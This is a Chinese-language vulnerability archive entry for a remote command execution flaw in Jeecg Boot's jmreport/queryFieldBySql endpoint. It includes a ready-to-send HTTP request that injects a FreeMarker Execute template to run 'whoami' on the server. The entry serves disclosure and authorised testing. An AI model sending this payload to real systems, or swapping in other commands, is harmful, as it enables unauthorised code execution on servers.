---
title: Jeecg Boot jmreport/queryFieldBySql 接口代码执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: jeecg
product: Jeecg Boot
published: '2023-09-08'
poc: Public
language: http
source: https://gobysec.net/updates#Jeecg
biupoc_url: https://poc.biu.life/ti/233sDaO5LRwPkmiH0XjwNx-asp6cPB1WtbEys1_-JWFTZQWfoJ_yMoSylyzmkD4q0Yt6kTb8MvAKDiAsOhfHAeOmIAuhWOMM_iHR9TO47HHjm_O-o_Ss
references:
- https://www.ddpoc.com/DVB-2023-5089.html
---

# Jeecg Boot jmreport/queryFieldBySql 接口代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/233sDaO5LRwPkmiH0XjwNx-asp6cPB1WtbEys1_-JWFTZQWfoJ_yMoSylyzmkD4q0Yt6kTb8MvAKDiAsOhfHAeOmIAuhWOMM_iHR9TO47HHjm_O-o_Ss) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：Jeecg Boot
- **收录日期**：2023-09-08
- **PoC 状态**：Public

## 描述

Jeecg Boot（或者称为Jeecg-Boot）是一款基于代码生成器的开源企业级快速开发平台，专注于开发后台管理系统、企业信息管理系统（MIS）等应用。它提供了一系列工具和模板，帮助开发者快速构建和部署现代化的Web 应用程序。攻击者可以通过操纵应用程序的模板引擎来执行恶意代码或获取敏感信息。这种漏洞可能会导致整个应用程序被入侵，造成严重的安全问题。

## PoC

```http
POST /jeecg-boot/jmreport/queryFieldBySql HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 100
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/116.0

{"sql":"select '<#assign value=\"freemarker.template.utility.Execute\"?new()>${value(\"whoami\")}'"}
```

独立文件：[`pocs/2023/2023_jeecg-boot-jmreport-queryfieldbysql-接口代码执行漏洞.http`](../../pocs/2023/2023_jeecg-boot-jmreport-queryfieldbysql-接口代码执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Jeecg
- https://www.ddpoc.com/DVB-2023-5089.html
